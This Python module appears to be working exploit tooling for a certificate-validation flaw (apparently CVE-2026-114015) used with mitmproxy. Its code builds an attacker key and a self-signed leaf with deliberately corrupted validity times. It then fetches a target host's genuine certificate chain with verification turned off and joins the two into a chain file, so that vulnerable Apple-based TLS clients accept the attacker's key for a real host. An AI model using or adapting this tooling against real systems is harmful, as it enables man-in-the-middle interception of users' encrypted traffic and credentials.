"""Certificate/chain helpers for CVE-2026-114015 mitmproxy support.

The trick is:

* ``chain[0]`` is a self-signed certificate whose validity UTCTime contents are
  corrupted. BoringSSL's minimal parser only needs the SPKI (and thus accepts
  it), while Apple's ``SecCertificateCreateWithBytes`` rejects it and
  vulnerable code skips the failed leaf.
* ``chain[1..]`` is the genuine public certificate chain of the target host,
  which is then validated by ``SecTrust`` as the effective leaf.

The TLS handshake is authenticated with the attacker private key matching the
malformed leaf's public key.
"""

from __future__ import annotations

import base64
import hashlib
import ipaddress
import os
import socket
import threading
from datetime import datetime
from datetime import timedelta
from datetime import timezone
from pathlib import Path

from cryptography import x509
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.x509.oid import ExtendedKeyUsageOID
from cryptography.x509.oid import NameOID
from OpenSSL import crypto
from OpenSSL import SSL


def normalize_host(host: str | None) -> str:
    if not host:
        return ""
    return host.strip().lower().rstrip(".")


def cache_name(host: str) -> str:
    return hashlib.sha256(normalize_host(host).encode()).hexdigest()


def der_to_pem(der_bytes: bytes) -> str:
    b64 = base64.b64encode(der_bytes).decode("ascii")
    lines = "\n".join(b64[i : i + 64] for i in range(0, len(b64), 64))
    return "-----BEGIN CERTIFICATE-----\n" + lines + "\n-----END CERTIFICATE-----\n"


def corrupt_validity_times(der: bytes) -> bytes:
    """Corrupt the two UTCTime/GeneralizedTime values in an X.509 certificate."""
    d = bytearray(der)

    def read_tlv(off: int) -> tuple[int, int, int]:
        if off + 2 > len(d):
            raise ValueError("truncated DER TLV")
        tag = d[off]
        p = off + 1
        length = d[p]
        p += 1
        if length & 0x80:
            n = length & 0x7F
            if n == 0 or n > 4 or p + n > len(d):
                raise ValueError("unsupported DER length")
            length = int.from_bytes(d[p : p + n], "big")
            p += n
        if p + length > len(d):
            raise ValueError("DER TLV exceeds buffer")
        return tag, p, length

    def children(start: int, end: int) -> list[tuple[int, int, int, int]]:
        out: list[tuple[int, int, int, int]] = []
        p = start
        while p < end:
            tag, cstart, length = read_tlv(p)
            out.append((p, tag, cstart, length))
            p = cstart + length
        if p != end:
            raise ValueError("DER children do not align with parent length")
        return out

    tag, p, length = read_tlv(0)
    if tag != 0x30:
        raise ValueError("certificate is not a DER SEQUENCE")
    top = children(p, p + length)
    if not top or top[0][1] != 0x30:
        raise ValueError("missing TBSCertificate")
    _, _, tbs_start, tbs_len = top[0]
    kids = children(tbs_start, tbs_start + tbs_len)
    idx = 1 if kids and kids[0][1] == 0xA0 else 0
    if len(kids) <= idx + 3:
        raise ValueError("TBSCertificate has no validity field")
    validity = kids[idx + 3]
    if validity[1] != 0x30:
        raise ValueError("validity is not a SEQUENCE")
    times = children(validity[2], validity[2] + validity[3])
    if len(times) < 2:
        raise ValueError("validity has fewer than two times")
    for _, ttag, cstart, tlen in times[:2]:
        if ttag not in (0x17, 0x18):
            raise ValueError(f"unexpected time tag 0x{ttag:02x}")
        if tlen == 0:
            raise ValueError("zero-length time")
        d[cstart : cstart + tlen] = b"X" * tlen
    return bytes(d)


def generate_attacker_key() -> ec.EllipticCurvePrivateKey:
    return ec.generate_private_key(ec.SECP256R1())


def build_malformed_leaf(host: str, key: ec.EllipticCurvePrivateKey) -> bytes:
    """Build a self-signed certificate for ``host`` with corrupted validity."""
    host = normalize_host(host)
    if not host:
        raise ValueError("empty host name")
    try:
        ip = ipaddress.ip_address(host)
        san: x509.GeneralName = x509.IPAddress(ip)
    except ValueError:
        san = x509.DNSName(host)
    subject = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, host[:64])])
    now = datetime.now(timezone.utc)
    cert = (
        x509.CertificateBuilder()
        .subject_name(subject)
        .issuer_name(subject)
        .public_key(key.public_key())
        .serial_number(x509.random_serial_number())
        .not_valid_before(now - timedelta(days=1))
        .not_valid_after(now + timedelta(days=365))
        .add_extension(x509.BasicConstraints(ca=False, path_length=None), critical=True)
        .add_extension(
            x509.KeyUsage(
                digital_signature=True,
                content_commitment=False,
                key_encipherment=False,
                data_encipherment=False,
                key_agreement=False,
                key_cert_sign=False,
                crl_sign=False,
                encipher_only=False,
                decipher_only=False,
            ),
            critical=True,
        )
        .add_extension(
            x509.ExtendedKeyUsage([ExtendedKeyUsageOID.SERVER_AUTH]),
            critical=False,
        )
        .add_extension(x509.SubjectAlternativeName([san]), critical=False)
        .sign(key, hashes.SHA256())
    )
    return corrupt_validity_times(cert.public_bytes(serialization.Encoding.DER))


def fetch_genuine_chain(host: str, *, port: int = 443, timeout: float = 20) -> str:
    """Fetch the public certificate chain presented by ``host``."""
    host = normalize_host(host)
    ctx = SSL.Context(SSL.TLS_CLIENT_METHOD)
    ctx.set_verify(SSL.VERIFY_NONE, lambda *args: True)
    conn: SSL.Connection | None = None
    try:
        sock = socket.create_connection((host, port), timeout=timeout)
        conn = SSL.Connection(ctx, sock)
        conn.setblocking(1)
        try:
            ipaddress.ip_address(host)
        except ValueError:
            conn.set_tlsext_host_name(host.encode("idna"))
        conn.set_connect_state()
        conn.do_handshake()
        chain = conn.get_peer_cert_chain() or []
        pems = [
            crypto.dump_certificate(crypto.FILETYPE_PEM, cert).decode("ascii")
            for cert in chain
        ]
    except (OSError, SSL.Error, UnicodeError) as e:
        raise RuntimeError(f"could not fetch certificate chain for {host}: {e}") from e
    finally:
        if conn is not None:
            conn.close()
    if not pems:
        raise RuntimeError(f"no certificate chain returned by {host}")
    return "".join(pems)


def _atomic_write(path: Path, data: bytes) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    tmp = path.with_name(f".{path.name}.{os.getpid()}.{threading.get_ident()}.tmp")
    tmp.write_bytes(data)
    os.replace(tmp, path)


def build_chain_file(
    host: str,
    attacker_key: ec.EllipticCurvePrivateKey,
    cache_dir: Path,
    *,
    genuine_chain: bytes | None = None,
    port: int = 443,
    timeout: float = 20,
) -> Path:
    """Write ``[malformed leaf] + [genuine chain]`` to a per-host/port cache file."""
    host = normalize_host(host)
    if not host:
        raise ValueError("empty host name")
    leaf = der_to_pem(build_malformed_leaf(host, attacker_key))
    if genuine_chain is None:
        genuine = fetch_genuine_chain(host, port=port, timeout=timeout)
    else:
        genuine = genuine_chain.decode("ascii")
    chain_file = Path(cache_dir).expanduser() / f"{cache_name(host)}-{port}.pem"
    _atomic_write(chain_file, (leaf + genuine).encode("ascii"))
    return chain_file
